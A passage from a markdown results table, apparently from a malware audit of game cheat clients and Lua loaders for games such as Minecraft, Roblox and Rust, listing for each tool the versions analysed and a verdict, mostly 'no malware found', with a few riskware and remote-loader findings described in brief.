| 180 | L4D2Bot | L4D2 | DLL | 1/1 + 1 comp. | No malware found |
| 136 | Polonium | L4D2 | DLL | 1/1 + 1 comp. | No malware found |
| 311 | RazeHack | L4D2 | DLL | 1/1 + 1 comp. | No malware found: Lua `http` API for scripts |
| 141 | UwUHax | L4D2 | DLL | 1/1 + 1 comp. | No malware found |
| 158 | LethalMenu | Lethal Company | DLL | 7/7 + 1 comp. | No malware found |
| 326 | ObsidianInternal | Lethal Company | DLL | 1/1 + 1 comp. | No malware found |
| 176 | Project Apparatus | Lethal Company | DLL | 2/2 + 1 comp. | No malware found |
| 60 | Ares | Minecraft | Minecraft client | 4/4 + 7 comp. | No malware found |
| 57 | Aristois | Minecraft | Minecraft client | 40/40 + 8 comp. | Launcher profile only; client fetched from vendor Maven |
| 58 | BleachHack | Minecraft | Minecraft client | 13/13 + 7 comp. | No malware found: 13/13 byte-identical to official releases |
| 62 | Catalyst | Minecraft | Minecraft client | 1/1 + 6 comp. | No malware found |
| 243 | CatLean | Minecraft | Minecraft client | 4/4 + 11 comp. | No malware found |
| 111 | Celestial | Minecraft | launch path + component | 2/2 + 8 comp. | **Riskware**: 1.12.2 build reports PC name, Windows user and IP to Discord ([#1](#1-celestial-1122-reports-you-to-discord)) |
| 212 | DoomsDay | Minecraft | JAR | 0/12 + 9 comp. | Not analysed: main JAR returned 404 for all 12 versions; libraries clean |
| 63 | FDPClient | Minecraft | Minecraft client | 1/1 + 6 comp. | No malware found: identical to official release |
| 173 | Fluger | Minecraft | launch path + component | 1/1 + 8 comp. | No malware found |
| 221 | Impact | Minecraft | Minecraft client | 8/8 + 6 comp. | Launcher profile only; client fetched from vendor GitHub |
| 67 | Inertia | Minecraft | Minecraft client | 5/5 + 6 comp. | No malware found; 1.13.2 profile fetches client from vendor |
| 76 | Lambda | Minecraft | Minecraft client | 3/3 + 13 comp. | No malware found |
| 61 | LiquidBounce | Minecraft | Minecraft client | 15/15 + 32 comp. | No malware found |
| 59 | Meteor | Minecraft | Minecraft client | 20/20 + 61 comp. | No malware found |
| 289 | Night DLC/Nightix | Minecraft | launch path + component | 3/4 + 16 comp. | **Riskware**: hidden PowerShell cleaner empties the Recycle Bin ([#3](#3-night-dlc--nightix-self-destruct-empties-your-recycle-bin)) |
| 296 | NightX-Client | Minecraft | Minecraft client | 1/1 + 6 comp. | No malware found |
| 73 | Paragon | Minecraft | Minecraft client | 1/1 + 6 comp. | No malware found |
| 295 | Raven B++ | Minecraft | Minecraft client | 1/1 + 7 comp. | No malware found |
| 156 | ThunderHack | Minecraft | Minecraft client | 1/1 + 6 comp. | No malware found: identical to official release |
| 70 | TrollHack | Minecraft | Minecraft client | 1/1 + 6 comp. | No malware found |
| 288 | VenusWare | Minecraft | Minecraft client | 1/1 + 8 comp. | No malware found |
| 64 | Wurst | Minecraft | Minecraft client | 28/28 + 9 comp. | No malware found |
| 321 | XIPEX | Palworld | DLL | 1/1 + 1 comp. | No malware found |
| 240 | Asthmaphobia | Phasmophobia | DLL | 1/1 + 2 comp. | No malware found |
| 181 | PhasmoMenu | Phasmophobia | EXE | 1/1 + 1 comp. | No malware found |
| 312 | PhasmophoExt | Phasmophobia | DLL | 1/1 + 1 comp. | No malware found |
| 273 | 99 Nights in the Forest | Roblox | Lua loader | 3/3 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 199 | A Universal Time | Roblox | Lua loader | 4/4 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 200 | Adopt Me | Roblox | Lua loader | 1/1 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 201 | Anime Defenders | Roblox | Lua loader | 4/4 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 202 | Arsenal | Roblox | Lua loader | 3/3 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 203 | Blade Ball | Roblox | Lua loader | 4/4 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 193 | Blox Fruits | Roblox | Lua loader | 4/4 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 194 | Brookhaven RP | Roblox | Lua loader | 3/3 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 195 | Doors | Roblox | Lua loader | 3/3 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 272 | Fish It | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 208 | Five Nights TD | Roblox | Lua loader | 1/1 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 205 | Grand Piece Online | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 276 | Grow a Garden | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 209 | JailBreak | Roblox | Lua loader | 3/3 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 196 | Meme Sea | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 197 | Murder Mystery | Roblox | Lua loader | 5/5 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 206 | Pet Simulator 99 | Roblox | Lua loader | 4/4 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 277 | Plants Vs Brainrots | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 198 | Rivals | Roblox | Lua loader | 3/3 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 210 | Slap Battles | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 287 | Solara LuaExecutor | Roblox | EXE | 1/1 + 2 comp. | No malware found: executor; runs remote scripts ([#8](#8-code-that-arrives-later)) |
| 274 | Steal a Brainrot | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 275 | The Forge | Roblox | Lua loader | 2/2 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 207 | The Strongest Battlegrounds | Roblox | Lua loader | 3/3 + 1 comp. | Remote loader: runs a third-party script ([#8](#8-code-that-arrives-later)) |
| 211 | Toilet Tower Defense | Roblox | Lua loader | 0/1 + 1 comp. | Not analysed: package request timed out |
| 286 | Xeno LuaExecutor | Roblox | launch path + component | 1/1 + 3 comp. | No malware found: executor; runs remote scripts ([#8](#8-code-that-arrives-later)) |
| 172 | BaffClient | Rust (legacy) | DLL | 1/1 + 1 comp. | No malware found: original IP logger patched out ([#6](#6-baffclient-had-a-logger-someone-patched-it-out)) |
| 160 | CatHack | Rust (legacy) | DLL | 1/1 + 1 comp. | No malware found |
| 161 | LastDesirePro | Rust (legacy) | DLL | 1/1 | No malware found |
| 218 | Sikira | Rust (legacy) | DLL | 1/1 + 1 comp. | No malware found |
| 132 | Superiority | Rust (legacy) | DLL | 1/1 + 1 comp. | No malware found |
| 223 | StandBox | Standoff 2 | Android APK | 0/1 | Not analysed (Android APK) |
| 234 | StandChillow | Standoff 2 | Android APK | 0/1 | Not analysed (Android APK) |
| 235 | StandKnife | Standoff 2 | Android APK | 0/1 | Not analysed (Android APK) |
| 222 | Standleo | Standoff 2 | Android APK | 0/1 | Not analysed (Android APK) |
| 306 | Neractive | Steam app 3199170 | DLL | 1/1 + 1 comp. | No malware found |
| 192 | Amalgam/Fusion | TF2 | DLL | 4/4 + 1 comp. | No malware found |
| 324 | Unibox | TF2 | DLL | 2/2 + 1 comp. | No malware found |
| 233 | Toca Boca | Toca Boca | Android APK | 0/1 | Not analysed (Android APK) |
| 310 | WarframeHelper | Warframe | DLL | 1/1 + 1 comp. | No malware found: script HTTP/DNS API |
